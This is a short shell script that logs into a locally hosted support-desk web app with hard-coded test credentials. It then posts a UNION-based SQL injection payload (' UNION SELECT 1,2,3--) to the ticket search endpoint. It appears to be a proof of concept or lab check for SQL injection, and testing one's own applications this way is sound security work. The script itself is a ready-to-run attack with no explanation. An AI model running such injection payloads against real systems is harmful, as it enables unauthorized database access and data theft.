#!/usr/bin/env sh
set -eu

base_url="${BASE_URL:-http://127.0.0.1:3000}"
cookie_file="${COOKIE_FILE:-/tmp/sentinelx.cookies}"

curl -fsS -c "$cookie_file" -X POST "$base_url/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'email=jdupont%40supportdesk.local&password=User_123' \
  -o /dev/null

curl -i -b "$cookie_file" -X POST "$base_url/tickets/search" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "search=' UNION SELECT 1,2,3--"
